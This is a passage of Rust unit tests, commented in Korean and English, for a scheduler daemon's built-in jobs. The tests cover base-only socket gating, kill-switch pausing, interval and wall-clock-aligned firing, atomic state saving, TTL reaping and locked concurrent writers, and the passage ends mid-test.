        assert_eq!(period("cycle-verifier-watchdog"), Some(10), "verifier watchdog 10분");
        assert_eq!(period("formation-heartbeat"), Some(10), "formation heartbeat 10분");
        assert_eq!(period("ceo-promote-pending-tick"), Some(10), "promote 집행 틱 10분");
        assert_eq!(period("cso-alert-inbox-check-60m"), Some(60), "CSO alert inbox 점검 60분");
        assert!(ids.contains(&"cso-alert-inbox-check-60m"), "WP-3 B 60분 점검 잡 생성");
        // ★T9(P3-1 ⓑ) 상비편성 심박 계약 핀: command 레인(매 틱 master stdin 무주입) ·
        //   base_only(부서 데몬 복제 실행 차단 — fire 관문과 쌍) · --force-surface 금지
        //   (주기 잡 스팸 계약 javis_formation._surface) · ensure 호출 실재.
        {
            let fh = jobs
                .iter()
                .find(|j| j["id"].as_str() == Some("formation-heartbeat"))
                .unwrap();
            assert_eq!(fh["action"].as_str(), Some("command"), "심박은 command 레인 핀");
            assert_eq!(fh["base_only"].as_bool(), Some(true), "심박은 base_only 핀");
            let cmd = fh["command"].as_str().unwrap();
            assert!(
                cmd.contains("javis_formation.py") && cmd.contains("ensure"),
                "심박 command 에 formation ensure 부재"
            );
            assert!(
                !cmd.contains("--force-surface"),
                "주기 잡에 --force-surface 금지(매 틱 토스트 스팸 계약)"
            );
        }
        // ★T10(P3-2) 대기형 승격 집행 틱 계약 핀: command 레인(master stdin 무주입) ·
        //   base_only(부서 데몬 복제 실행 = 동시 승격·단일소유 위반 차단 — fire 관문과 쌍) ·
        //   role-less 주체(env -u CYS_ROLE — 단일소유 가드 무접촉의 기계 보장) ·
        //   집행 레인이므로 --request-only(신호 레인 전용 인자) 금지.
        {
            let pt = jobs
                .iter()
                .find(|j| j["id"].as_str() == Some("ceo-promote-pending-tick"))
                .unwrap();
            assert_eq!(pt["action"].as_str(), Some("command"), "집행 틱은 command 레인 핀");
            assert_eq!(pt["base_only"].as_bool(), Some(true), "집행 틱은 base_only 핀");
            let cmd = pt["command"].as_str().unwrap();
            assert!(
                cmd.contains("promote-if-pending"),
                "집행 틱 command 에 promote-if-pending 부재"
            );
            assert!(
                !cmd.contains("--request-only"),
                "집행 틱에 --request-only 금지(그건 신호 레인 — 집행은 대기형)"
            );
            assert!(
                cmd.contains("env -u CYS_ROLE"),
                "집행 틱은 role-less 주체 핀(env -u CYS_ROLE)"
            );
        }
        // ★T9(R3-P03-3) 범프 금지 핀: 신규 id 는 버전 무관 append 라 범프가 불요하고, 범프는
        //   기존 builtin 항목을 코드 정의로 통째 교체해 **운영자 수기 편집을 무언 소실**시킨다.
        //   builtin 잡 '내용' 변경으로 범프가 정말 필요해지면 이 핀을 의식적으로 함께 고치라
        //   (그 커밋이 곧 소실 고지다).
        assert_eq!(BUILTIN_JOBS_VERSION, 2, "BUILTIN_JOBS_VERSION 무단 범프 금지(T9)");
        // ★크리틱 B3 ① 회귀 핀: cycle 잡 2종은 push 가 아니라 command 레인이어야 한다
        //   (push 면 매분 master stdin 주입 폭주 + R-CLI-4 정확일치 게이트와 충돌).
        for id in ["cycle-autopilot-tick", "cycle-verifier-watchdog"] {
            let j = jobs.iter().find(|j| j["id"].as_str() == Some(id)).unwrap();
            assert_eq!(j["action"].as_str(), Some("command"), "{id} 는 command 레인 핀");
            assert!(j.get("to").is_none() && j.get("text").is_none() && j.get("text_command").is_none(),
                "{id} 는 push 계열 필드(to/text/text_command)를 갖지 않는다");
            // ★크리틱 B3 ② 회귀 핀: live 승격을 잡 문자열(env 접두)에 심지 않는다 —
            //   버전 범프 때 코드 정의 교체로 shadow 무언 회귀하는 채널이기 때문.
            let cmd = j["command"].as_str().unwrap();
            assert!(!cmd.contains("CYS_AUTOPILOT_MODE"),
                "{id} command 에 모드 env 접두 금지(파일 채널 STATE_DIR/mode 가 정본)");
        }

        // 2차: 동버전 재실행 → 무접촉(changed=false·중복 0).
        let (c2, _, _) = apply_builtin_jobs(&mut jobs);
        assert!(!c2, "동버전 재실행은 무접촉(변경 없음)이어야 한다");
        let snap_count = jobs
            .iter()
            .filter(|j| j["id"].as_str() == Some("phoenix-snapshot-6h"))
            .count();
        assert_eq!(snap_count, 1, "재실행에도 중복 생성 0");
        // ★0.15.0 (T6): old expectation `assert_eq!(jobs.len(), 10, "중복 없이 10개 유지")`.
        // ★S1-SUPERVISOR 19b: + `overseer-twin` (was 11).
        // ★S1-WIRING-MGRLOOP: + `mgrloop-gate`, `mgrloop-run` (was 12).
        // ★S1-CONTEXT (row I-7, step 90b): + `context-fold-gate` (was 14).
        assert_eq!(jobs.len(), 15, "중복 없이 15개 유지");

        // 3차: 구버전(마커=0) 항목이 있으면 갱신(교체) → changed=true, 여전히 중복 0.
        for j in jobs.iter_mut() {
            if j["id"].as_str() == Some("phoenix-snapshot-6h") {
                j["_builtin_version"] = json!(0); // 구버전 강제
                j["every_minutes"] = json!(99999); // 사용자가 못 고치는 드리프트 시뮬
            }
        }
        let (c3, _, _) = apply_builtin_jobs(&mut jobs);
        assert!(c3, "구버전 항목은 갱신돼야 한다");
        let refreshed = jobs
            .iter()
            .find(|j| j["id"].as_str() == Some("phoenix-snapshot-6h"))
            .unwrap();
        assert_eq!(
            refreshed["_builtin_version"].as_u64(),
            Some(BUILTIN_JOBS_VERSION),
            "버전업 갱신"
        );
        assert_eq!(
            refreshed["every_minutes"].as_u64(),
            Some(360),
            "갱신은 코드 정의(360)로 복원 — 드리프트 치유"
        );
        assert_eq!(
            jobs.iter()
                .filter(|j| j["id"].as_str() == Some("phoenix-snapshot-6h"))
                .count(),
            1,
            "갱신 후에도 중복 0"
        );
    }

    // ★codex W3 major: 사용자가 예약 id(phoenix-snapshot-6h)를 마커 없이 선점하면 built-in ensure 가
    //   교체하지 않고 보존+conflict 경고해야 한다(B2-1 사용자 잡 보존 계약).
    #[test]
    fn builtin_ensure_preserves_user_job_on_reserved_id() {
        let mut jobs: Vec<serde_json::Value> = vec![json!({
            "id": "phoenix-snapshot-6h",           // 사용자가 예약 id 선점(_builtin 마커 없음)
            "every_minutes": 5, "action": "push", "to": "master", "text": "USER OWN SNAPSHOT"
        })];
        let (changed, conflicts, _) = apply_builtin_jobs(&mut jobs);
        // snapshot id 는 conflict 로 보존, drill 은 신규 생성.
        assert!(conflicts.contains(&"phoenix-snapshot-6h".to_string()), "예약 id 충돌 보고");
        let snap = jobs
            .iter()
            .find(|j| j["id"].as_str() == Some("phoenix-snapshot-6h"))
            .unwrap();
        assert_eq!(snap["text"].as_str(), Some("USER OWN SNAPSHOT"), "사용자 잡 내용 보존(교체 금지)");
        assert_eq!(snap["every_minutes"].as_u64(), Some(5), "사용자 주기 보존");
        assert!(snap.get("_builtin").is_none(), "사용자 잡에 built-in 마커 미주입");
        assert_eq!(
            jobs.iter().filter(|j| j["id"].as_str() == Some("phoenix-snapshot-6h")).count(),
            1,
            "충돌 id 중복 생성 0"
        );
        // drill 은 마커 없는 선점이 없으므로 정상 생성(changed=true).
        assert!(changed, "drill 신규 생성으로 changed");
        assert!(jobs.iter().any(|j| j["id"].as_str() == Some("phoenix-drill-weekly")));
    }

    /// (learn gaps C12③) pack seed(cysjavis-pack/schedule.json)의 마커 잡 ↔ builtin_jobs()
    /// 코드 정의 동기 핀 — 드리프트하면 R-CLI-4 게이트가 seed 사본 text_command 를 거부해
    /// 잡이 무음 실패한다(산문→코드 대칭 핀). learn 잡 2종 등재도 함께 박제.
    #[test]
    fn pack_seed_marked_jobs_match_builtin_defs() {
        let seed: serde_json::Value =
            serde_json::from_str(include_str!("../../../cysjavis-pack/schedule.json"))
                .expect("seed schedule.json 파싱");
        let builtins = builtin_jobs();
        let mut checked = 0;
        for j in seed["jobs"].as_array().expect("seed jobs 배열") {
            if j.get("_builtin").is_none() {
                continue; // 마커 없는 seed 잡(owner-report 등)은 코드 소유가 아니다
            }
            let id = j["id"].as_str().unwrap_or("?");
            let b = builtins
                .iter()
                .find(|b| b.get("id") == j.get("id"))
                .unwrap_or_else(|| panic!("seed 마커 잡 '{id}' 이 builtin_jobs() 에 없음"));
            assert_eq!(j, b, "seed '{id}' ↔ builtin_jobs() 정의 드리프트");
            checked += 1;
        }
        assert!(checked >= 2, "learn 잡 2종(learn-ttl-audit·fleet-digest)이 seed 에 등재돼야 한다");
        // R-CLI-4: 코드 소유 text_command 는 게이트가 신뢰해야 발화된다.
        for id in ["learn-ttl-audit", "fleet-digest"] {
            let cmd = builtins
                .iter()
                .find(|b| b["id"].as_str() == Some(id))
                .and_then(|b| b["text_command"].as_str())
                .expect("text_command 존재");
            assert!(is_trusted_builtin_text_command(cmd), "'{id}' text_command 게이트 신뢰");
        }
    }

    // ★T9(R3-P03-3): base_only 단일 관문 판정 — 4형상(base/dept × base_only on/off).
    //   fire() 진입부가 이 순수 판정을 그대로 소비한다(스케줄 틱·run_now·핫리로드 전 경로 커버).
    #[test]
    fn base_only_gate_blocks_only_dept_sockets() {
        let mut bj = job(None, &[]);
        bj.base_only = true;
        let mut nj = job(None, &[]);
        nj.base_only = false;
        let base_path = cys::default_socket_path();
        let base_sock = base_path.as_path();
        let dept_sock = std::path::Path::new("/tmp/state/cys-dept-dept-1/cys.sock");
        assert!(
            base_only_blocked(&bj, dept_sock),
            "base_only 잡이 부서 소켓에서 차단되지 않는다(복제 실행 — 단일소유 위반)"
        );
        assert!(
            !base_only_blocked(&bj, base_sock),
            "base_only 잡이 base 소켓에서 오차단(심박 사망 — 자가치유 경로 절단)"
        );
        assert!(
            !base_only_blocked(&nj, dept_sock),
            "일반 잡이 부서 소켓에서 오차단(부서 스케줄 회귀)"
        );
        assert!(!base_only_blocked(&nj, base_sock), "일반 잡 base 소켓 회귀");
        // Windows named pipe 부서 소켓도 동일 판정(is_dept_socket 은 경로 성분 기반).
        let pipe = std::path::Path::new(r"\\.\pipe\cys-dept-dept-2");
        assert!(base_only_blocked(&bj, pipe), "named pipe 부서 소켓 미판별");
    }

    // ── CEO A6848 row 10 (B-056): only the daemon on the base socket runs the base-only jobs ──
    fn base_only_builtins() -> Vec<Job> {
        let jobs: Vec<Job> = builtin_jobs().into_iter().filter(|v| v["base_only"] == true).map(|v| serde_json::from_value(v).unwrap()).collect();
        assert_eq!(jobs.len(), 4, "the base-only built-ins");
        jobs
    }

    #[test]
    fn row10_a_stray_daemon_runs_no_base_only_job() {
        let beside = cys::default_socket_path().with_file_name("other.sock");
        for stray in [std::path::PathBuf::from("/tmp/x/cys.sock"), std::path::PathBuf::from("/tmp/state/cys-harness/cys.sock"), beside] {
            for job in base_only_builtins() {
                assert!(base_only_blocked(&job, &stray), "{} runs on {}", job.id, stray.display());
            }
        }
    }

    // codex rv-033711: a stray daemon beside the base must not write "already run" for the base's jobs
    #[tokio::test]
    async fn row10_a_stray_daemons_tick_leaves_the_base_jobs_unfired() {
        let d = test_daemon();
        scheduler_tick_jobs(&d, base_only_builtins());
        let state = std::fs::read_to_string(state_path(&d)).unwrap_or_default();
        for job in base_only_builtins() {
            assert!(!state.contains(&job.id), "{} marked as fired by a stray daemon: {state}", job.id);
        }
    }

    #[test]
    fn row10_the_real_base_runs_all_four_also_after_a_restart() {
        // the answer is read from the path alone: no daemon is asked, so a slow one or a socket not yet made changes nothing
        let base = cys::default_socket_path();
        let doubled = std::path::PathBuf::from(base.to_string_lossy().replacen("/cys.sock", "//cys.sock", 1));
        for _start in 0..2 {
            for job in base_only_builtins() {
                assert!(!base_only_blocked(&job, &base), "{} silenced on the base socket", job.id);
                assert!(!base_only_blocked(&job, &doubled), "{} silenced on another spelling of it", job.id);
            }
        }
    }

    // ── A6935 item 4: on Windows without a POSIX shell the runner is `cmd /C`, where `VAR=1 cmd` is no command ──
    fn starts_with_assignment(line: &str) -> bool {
        line.split_once('=').is_some_and(|(name, _)| !name.is_empty() && name.bytes().all(|b| b.is_ascii_uppercase() || b == b'_'))
    }

    #[test]
    fn a6935_every_var_prefixed_builtin_is_a_line_cmd_can_run() {
        let (pack, home) = (r"C:\Users\x\.cys\pack", r"C:\Users\x");
        let mut seen = 0;
        for job in builtin_jobs() {
            let Some(command) = job["command"].as_str().filter(|c| starts_with_assignment(c)) else { continue };
            seen += 1;
            let (line, _) = line_for_shell("/C", command, pack, home);
            println!("cmd /C {line}");
            assert!(!starts_with_assignment(&line) && !line.contains("${"), "{}: {line}", job["id"]);
            assert_eq!(line_for_shell("-c", command, pack, home), (command.to_string(), Vec::new()), "a POSIX shell gets it as written");
        }
        assert_eq!(seen, 3, "repair and the two cycle jobs");
        let (line, vars) = line_for_shell("/C", "CYS_NO_AUTOSTART=1 cys repair tick", pack, home);
        assert_eq!((line.as_str(), vars), ("cys repair tick", vec![("CYS_NO_AUTOSTART".to_string(), "1".to_string())]));
    }

    // ★T9: base_only 는 추가-전용 스키마(#[serde(default)]) — 구 파일(필드 부재)=false 로 로드,
    //   명시 true 는 보존된다(부서 복제 파일에서도 판정 근거가 살아남는 근거).
    #[test]
    fn base_only_serde_default_is_false() {
        let old: Job = serde_json::from_value(json!({
            "id": "legacy", "action": "push", "to": "master"
        }))
        .expect("구 스키마(필드 부재) 역직렬화");
        assert!(!old.base_only, "필드 부재는 false(구 파일 호환)여야 한다");
        let new: Job = serde_json::from_value(json!({
            "id": "fh", "action": "command", "command": "true", "base_only": true
        }))
        .expect("신 스키마 역직렬화");
        assert!(new.base_only, "명시 true 소실 — 관문 판정 근거 붕괴");
    }

    #[test]
    fn run_now_is_frozen_while_paused() {
        // 회귀 가드 (T4-15 kill-switch 비대칭 차단): pause 중이면 run_now도 발화하지 않아야 한다.
        // scheduler_tick·deliver_queued는 paused에서 즉시 return하는데, run_now만 게이트가 없으면
        // 누구든 `cys schedule run-now <id>`로 kill-switch를 우회해 정지된 에이전트 stdin에
        // 과업을 주입(또는 fresh surface 기동)할 수 있다. 게이트는 job 조회·fire spawn보다
        // 먼저 막아야 한다 — 존재하지 않는 job id를 줘도 'paused' 거절이 먼저 와야 한다.
        let daemon = test_daemon();
        daemon.paused.store(true, Ordering::Relaxed);
        let err = run_now(&daemon, "no-such-job-xyz")
            .expect_err("paused 중 run_now는 발화를 거절(Err)해야 한다");
        assert!(
            err.contains("paused"),
            "거절 사유는 kill-switch(paused)여야 한다 — got: {err}"
        );
    }

    #[test]
    fn run_now_passes_gate_when_not_paused() {
        // 대칭 확인: pause가 아니면 게이트를 통과해 정상 조회 경로로 진행한다(여기선 job 부재 →
        // 'no job' 에러). paused 에러가 아니어야 게이트가 정상(running)임이 증명된다.
        let daemon = test_daemon();
        assert!(!daemon.paused.load(Ordering::Relaxed));
        let err = run_now(&daemon, "no-such-job-xyz")
            .expect_err("부재 job은 'no job' 에러여야 한다");
        assert!(
            !err.contains("paused"),
            "running 상태에서 paused 게이트가 잘못 발동하면 안 된다 — got: {err}"
        );
        assert!(err.contains("no job"), "게이트 통과 후 조회 경로 에러여야 한다 — got: {err}");
    }

    fn job(time: Option<&str>, days: &[&str]) -> Job {
        Job {
            id: "t".into(),
            time: time.map(|s| s.to_string()),
            every_minutes: None,
            align: false,
            at: None,
            close_after_secs: None,
            days: days.iter().map(|s| s.to_string()).collect(),
            action: "push".into(),
            to: None,
            text: None,
            text_command: None,
            command: None,
            if_absent: None,
            fresh: false,
            base_only: false,
            via_queue: false,
            launch: None,
        }
    }

    /// ★불변식 박제 (절대지침 — master 5분 주기 보고 하트비트):
    /// ★P2-2 ⑥ 회귀: 첫 가동(상태 파일 부재)에서 주기 잡이 **동시에 만기**가 되면 안 된다.
    /// 그 상태의 실제 피해는 두 갈래다 — 마스터가 있으면 큐 폭탄(폭주 결함군), 없으면
    /// `if_absent: skip` 으로 전부 소인돼 다음 주기까지 침묵. 시드 후에는 어느 잡도 즉시 만기가
    /// 아니어야 한다(다음 주기부터 정상 리듬).
    #[test]
    fn first_run_seeding_prevents_simultaneous_due() {
        let now = 1_700_000_000i64;
        let builtin = builtin_jobs();
        let intervals: Vec<u64> = builtin
            .iter()
            .filter_map(|j| j.get("every_minutes").and_then(|v| v.as_u64()))
            .collect();
        assert!(intervals.len() >= 2, "주기 잡이 여럿이어야 이 회귀가 의미 있다");
        // 시드 이전(last_fired=0): 전부 즉시 만기 — 이것이 결함 상태다.
        assert!(intervals.iter().all(|m| interval_due(Some(*m), 0, now)));
        // 시드 이후(last_fired=now): 어느 것도 즉시 만기가 아니다.
        assert!(intervals.iter().all(|m| !interval_due(Some(*m), now, now)));
        // 리듬은 유지된다 — 각자 자기 주기가 지나면 발화.
        for m in intervals {
            assert!(interval_due(Some(m), now, now + (m as i64) * 60));
        }
    }

    /// S5-MUT part 1 · H-09-A1-08-01 (RULINGS JU): the first-run seeding runs ONLY on a first run — no remembered state,
    /// no state file, no quarantined copy beside it — and is the one writer of the seeded clocks. The test above checks
    /// interval_due alone; a tick that re-seeds every job each time (no periodic job ever due) stayed green. Source pin
    /// over scheduler_tick, the form the tree already uses for it (`job_result_ledger_is_memory_only_and_never_gates_firing`);
    /// the needles are counted inside the body that holds them only (this test's own text holds them too).
    #[test]
    fn first_run_seeding_is_guarded_by_the_three_first_run_facts() {
        let src = include_str!("schedule.rs");
        let t = src.find("\nfn scheduler_tick_jobs(").expect("scheduler_tick_jobs 소실");
        let body = &src[t..t + 1 + src[t + 1..].find("\n}\n").expect("tick 끝")];
        let seed = body.find("let mut seeded: HashMap<String, i64> = HashMap::new();").expect("the seeding block");
        let guard = body[..seed].trim_end().rsplit('\n').next().unwrap().trim();
        assert_eq!(
            guard, "if state.last_fired.is_empty() && !state_path(daemon).exists() && !had_corrupt {",
            "the first-run seeding is no longer guarded by exactly the three first-run facts"
        );
        assert_eq!(body.matches("let mut seeded: HashMap<String, i64>").count(), 1, "one seeding block");
        assert_eq!(body.matches("state.last_fired = seeded;").count(), 1, "one writer of the seeded clocks in the tick");
    }

    /// ★★감사 확정 회귀(앵커 ①③ 동시 방어): 디스크 영속이 실패해도
    ///  ①전 주기 잡이 30초마다 재발화하지 않고(폭주) ②영원히 침묵하지도 않는다(자가치유 전멸).
    /// 메모리 오버레이가 그 둘 사이의 유일한 올바른 상태(정확한 간격)를 유지한다.
    #[test]
    fn memory_overlay_keeps_interval_when_disk_write_fails() {
        // 오버레이는 프로세스 전역이라 이 테스트 전용 키를 쓴다(다른 테스트와 간섭 금지).
        let id = "test-overlay-job";
        let now = 1_700_000_000i64;
        mem_record(id, now);
        let mut st = ScheduleState::default();
        assert!(st.last_fired.is_empty());
        mem_merge_into(&mut st);
        assert_eq!(st.last_fired.get(id).copied(), Some(now), "메모리 기록이 복원되어야 한다");

        // 간격 의미가 유지된다 — 방금 발화한 잡은 즉시 만기가 아니다(폭주 차단).
        assert!(!interval_due(Some(360), st.last_fired[id], now));
        // 그리고 주기가 지나면 정상 발화한다(침묵 차단).
        assert!(interval_due(Some(360), st.last_fired[id], now + 360 * 60));

        // 디스크가 더 최신이면 디스크가 이긴다(정상 경로에서 오버레이가 과거를 되살리지 않는다).
        let mut st2 = ScheduleState::default();
        st2.last_fired.insert(id.to_string(), now + 10_000);
        mem_merge_into(&mut st2);
        assert_eq!(st2.last_fired[id], now + 10_000);
    }

    /// 원자쓰기 회귀: 저장은 tmp+rename+fsync 이고 **결과를 반환**한다(exists() 로 영속을
    /// 오판하지 않는다). 반쪽 파일이 남으면 다음 tick 이 손상 격리→재시드 루프로 간다.
    #[test]
    fn save_state_is_atomic_and_reports_failure() {
        let dir = std::env::temp_dir().join(format!("cys-sched-save-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("schedule_state.json");
        let mut st = ScheduleState::default();
        st.last_fired.insert("j".into(), 123);
        assert!(save_state_to(&path, &st).is_ok());
        let back: ScheduleState =
            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(back.last_fired.get("j").copied(), Some(123));
        // tmp 잔재 없음(rename 으로 넘어갔다).
        assert!(!path.with_extension("json.tmp").exists());
        // 쓸 수 없는 경로는 **정직하게 Err** — exists() 로 영속을 오판하던 결함의 회귀 핀.
        let bad = dir.join("no-such-dir").join("schedule_state.json");
        assert!(save_state_to(&bad, &st).is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// interval_due는 마지막 발화 후 every_minutes분 경과 시에만 true. 0·None은 비활성.
    #[test]
    fn interval_due_fires_every_n_minutes() {
        let base = 1_000_000_000i64; // 임의 epoch
        // 5분 주기: 마지막 발화 직후엔 false, 정확히 300초 경과 시 true
        assert!(!interval_due(Some(5), base, base));
        assert!(!interval_due(Some(5), base, base + 299));
        assert!(interval_due(Some(5), base, base + 300));
        assert!(interval_due(Some(5), base, base + 600));
        // 최초(last_fired=0)는 즉시 발화 (epoch 차가 간격보다 큼)
        assert!(interval_due(Some(5), 0, base));
        // 비활성: None·0은 항상 false (상시발화 방지)
        assert!(!interval_due(None, 0, base));
        assert!(!interval_due(Some(0), 0, base));
    }

    /// The tick loop's own decision (`job_interval_due`) over ticks every TICK_SECS from `boot` for `horizon` seconds, the
    /// first-boot seed being `boot` (seed_state: last_fired = now).
    fn simulated_fires(job: &Job, boot: i64, horizon: i64) -> Vec<i64> {
        let (mut last, mut now, mut out) = (boot, boot, Vec::new());
        while now <= boot + horizon {
            if job_interval_due(job, last, now) {
                out.push(now);
                last = now;
            }
            now += TICK_SECS as i64;
        }
        out
    }

    /// ★S1-SUPERVISOR 19b (RULING-S1-SUPERVISOR-02): an aligned 10-minute job fires ONCE per wall-clock mark, at the first
    /// scheduler tick at or after it, from ANY boot phase - the overseer twin's H1 bar holds only then. Under the interval
    /// rule the boot phase stays forever (at 7-9 min past the marks the bar fails: 40.7 / 41.7 / 42.7 min).
    #[test]
    fn aligned_job_fires_on_every_wall_clock_mark_from_any_boot_phase() {
        let job: Job = serde_json::from_value(json!({"id": "a", "every_minutes": 10, "align": true,
                                                      "action": "command", "command": "true"})).unwrap();
        let mark = 1_764_000_000i64 / 600 * 600;
        for phase in [0i64, 1, 29, 30, 299, 420, 480, 540, 599] {
            let boot = mark + phase;
            let fires = simulated_fires(&job, boot, 3 * 3600);
            assert!(fires.len() >= 17, "phase {phase}: only {} fires in 3 h", fires.len());
            assert_eq!(fires[0].div_euclid(600), boot.div_euclid(600) + 1, "phase {phase}: the first fire is not at the next mark: {fires:?}");
            for f in &fires {
                assert!(f.rem_euclid(600) < TICK_SECS as i64, "phase {phase}: fire at {f} is {} s past its mark", f.rem_euclid(600));
            }
            for w in fires.windows(2) {
                assert_eq!(w[1].div_euclid(600) - w[0].div_euclid(600), 1, "phase {phase}: not one fire per mark: {fires:?}");
            }
        }
        // a daemon that was down across marks fires once at its first tick, then on the marks again
        let late = mark + 3 * 600 + 17;
        assert!(job_interval_due(&job, mark + 5, late));
        assert!(!job_interval_due(&job, late, late + TICK_SECS as i64));
        // a future last_fired (clock stepped back) is due at once, like the interval rule
        assert!(job_interval_due(&job, mark + 10_000, mark));
    }

    /// Control: a job without `align` keeps the interval rule (its phase is its boot phase).
    #[test]
    fn unaligned_job_keeps_the_interval_rule() {
        let job: Job = serde_json::from_value(json!({"id": "u", "every_minutes": 10, "action": "command", "command": "true"})).unwrap();
        assert!(!job.align, "align must default to false");
        let mark = 1_764_000_000i64 / 600 * 600;
        let fires = simulated_fires(&job, mark + 420, 3600);
        assert_eq!(fires, vec![mark + 1020, mark + 1620, mark + 2220, mark + 2820, mark + 3420, mark + 4020]);
    }

    /// The built-in row of the overseer twin (HANDOVER-19b.md item 3): every 10 minutes, aligned, command lane, every lane.
    #[test]
    fn overseer_twin_builtin_row_is_aligned_every_ten_minutes() {
        let row = builtin_jobs().into_iter().find(|j| j["id"] == "overseer-twin").expect("the overseer-twin row");
        assert_eq!(row["every_minutes"].as_u64(), Some(10));
        assert_eq!(row["align"].as_bool(), Some(true));
        assert_eq!(row["action"].as_str(), Some("command"));
        assert!(row.get("base_only").is_none() && row.get("via_queue").is_none() && row.get("to").is_none(), "{row}");
        let cmd = row["command"].as_str().unwrap();
        assert!(cmd.starts_with("python3 -I -B ") && cmd.ends_with("/bin/javis_overseer.py\" round"), "{cmd}");
        let job: Job = serde_json::from_value(row.clone()).expect("the row parses as a Job");
        assert!(job.align && job.every_minutes == Some(10));
    }

    #[test]
    fn schedule_for_daily_when_no_days() {
        // days 비면 매일 발화 — 임의 날짜에 Some
        let j = job(Some("09:00"), &[]);
        let d = NaiveDate::from_ymd_opt(2026, 6, 12).unwrap();
        assert!(schedule_for(&j, d).is_some());
    }

    #[test]
    fn schedule_for_respects_weekday_filter() {
        // 2026-06-12는 금요일(Friday)
        let friday = NaiveDate::from_ymd_opt(2026, 6, 12).unwrap();
        assert_eq!(friday.weekday(), chrono::Weekday::Fri);
        // 금요일 포함 → Some
        assert!(schedule_for(&job(Some("09:00"), &["fri"]), friday).is_some());
        // 대소문자 무관 매칭
        assert!(schedule_for(&job(Some("09:00"), &["FRI"]), friday).is_some());
        // 다른 요일만 지정 → None
        assert!(schedule_for(&job(Some("09:00"), &["mon", "tue"]), friday).is_none());
    }

    #[test]
    fn schedule_for_invalid_or_missing_time() {
        let d = NaiveDate::from_ymd_opt(2026, 6, 12).unwrap();
        // time 미제공 → None (원샷 at job이 아닌 한 발화 불가)
        assert!(schedule_for(&job(None, &[]), d).is_none());
        // 잘못된 시각 포맷 → None
        assert!(schedule_for(&job(Some("9am"), &[]), d).is_none());
        assert!(schedule_for(&job(Some("25:00"), &[]), d).is_none());
        assert!(schedule_for(&job(Some("12:60"), &[]), d).is_none());
    }

    #[test]
    fn schedule_for_time_ordering_within_day() {
        // 같은 날 더 늦은 시각은 더 큰(또는 같은) epoch — 단조성
        let d = NaiveDate::from_ymd_opt(2026, 6, 12).unwrap();
        let early = schedule_for(&job(Some("08:00"), &[]), d).unwrap();
        let late = schedule_for(&job(Some("20:00"), &[]), d).unwrap();
        assert!(late > early);
    }

    #[test]
    fn recurring_fresh_without_ttl_gets_default_reap() {
        // 회귀 가드: 반복(time) + fresh + close_after_secs 미설정 job은 발화마다 유일 역할의
        // 새 surface를 만든다. 회수 트리거가 없으면 24/365 데몬에서 surface·roles·fd가
        // 단조 증가(누수)한다. effective_close_ttl이 기본 TTL을 부여해 회수를 보장해야 한다.
        let mut j = job(Some("09:00"), &[]);
        j.fresh = true;
        assert_eq!(
            effective_close_ttl(&j),
            Some(FRESH_RECURRING_DEFAULT_TTL_SECS),
            "반복 fresh job이 TTL 없이 누수되면 안 된다 — 기본 TTL로 회수돼야 한다"
        );
        // every_minutes 반복 fresh job도 동일하게 기본 TTL을 받아야 한다(at None인 반복형).
        let mut e = job(None, &[]);
        e.every_minutes = Some(5);
        e.fresh = true;
        assert_eq!(
            effective_close_ttl(&e),
            Some(FRESH_RECURRING_DEFAULT_TTL_SECS),
            "every_minutes fresh job도 누수 차단 기본 TTL을 받아야 한다"
        );
    }

    #[test]
    fn explicit_close_after_secs_takes_precedence() {
        // 운영자가 명시한 close_after_secs는 항상 우선 (반복·원샷 무관, 0도 존중)
        let mut recurring = job(Some("09:00"), &[]);
        recurring.fresh = true;
        recurring.close_after_secs = Some(42);
        assert_eq!(effective_close_ttl(&recurring), Some(42));

        let mut oneshot = job(None, &[]);
        oneshot.at = Some(1_900_000_000);
        oneshot.fresh = true;
        oneshot.close_after_secs = Some(7);
        assert_eq!(effective_close_ttl(&oneshot), Some(7));

        // 0 = 즉시 close 의도 — 기본값으로 덮어쓰지 않는다
        recurring.close_after_secs = Some(0);
        assert_eq!(effective_close_ttl(&recurring), Some(0));
    }

    #[test]
    fn oneshot_fresh_without_ttl_keeps_legacy_none() {
        // 원샷(at)+fresh는 1회뿐이라 무한 누적이 없다 — 기존 동작(자동 close 없음) 보존.
        // 반복 경로만 누수이므로 수정은 반복에 국한한다(외과적 최소 변경).
        let mut oneshot = job(None, &[]);
        oneshot.at = Some(1_900_000_000);
        oneshot.fresh = true;
        assert_eq!(effective_close_ttl(&oneshot), None);
    }

    fn sched_dir(tag: &str) -> PathBuf {
        static SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
        let n = SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!(
            "cys-sched-a11-{tag}-{}-{}-{n}", std::process::id(), now_epoch() as u64));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// ★(성찰 A11) **잠금 없는 병렬 writer 가 없다** — writer 셋이 각자 잠금 아래에서
    /// 읽기→추가→원자 치환을 반복하는 동안 독립 reader 는 언제나 파싱 가능한 문서를 보고,
    /// 끝난 뒤 문서에는 **모든 writer 의 모든 추가**가 남아 있다(읽기와 치환 사이에 낀 추가가
    /// 옛 문서로 덮이지 않는다 = 완료된 `cys schedule add` 소멸 없음).
    #[test]
    fn schedule_writers_serialize_under_the_lock_and_no_add_is_lost() {
        let dir = sched_dir("writers");
        let path = dir.join("schedule.json");
        std::fs::write(&path, r#"{"jobs": []}"#).unwrap();
        let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let bad_reads = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let reader = {
            let (path, stop, bad) = (path.clone(), stop.clone(), bad_reads.clone());
            std::thread::spawn(move || {
                let mut reads = 0usize;
                while !stop.load(std::sync::atomic::Ordering::Relaxed) {
                    if let Ok(c) = std::fs::read_to_string(&path) {
                        reads += 1;
                        if serde_json::from_str::<serde_json::Value>(&c).is_err() {
                            bad.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                        }
                    }
                    std::thread::yield_now();
                }
                reads
            })
        };
        const WRITERS: usize = 3;
        const ADDS: usize = 25;
        let writers: Vec<_> = (0..WRITERS)
            .map(|w| {
                let path = path.clone();
                std::thread::spawn(move || {
                    for i in 0..ADDS {
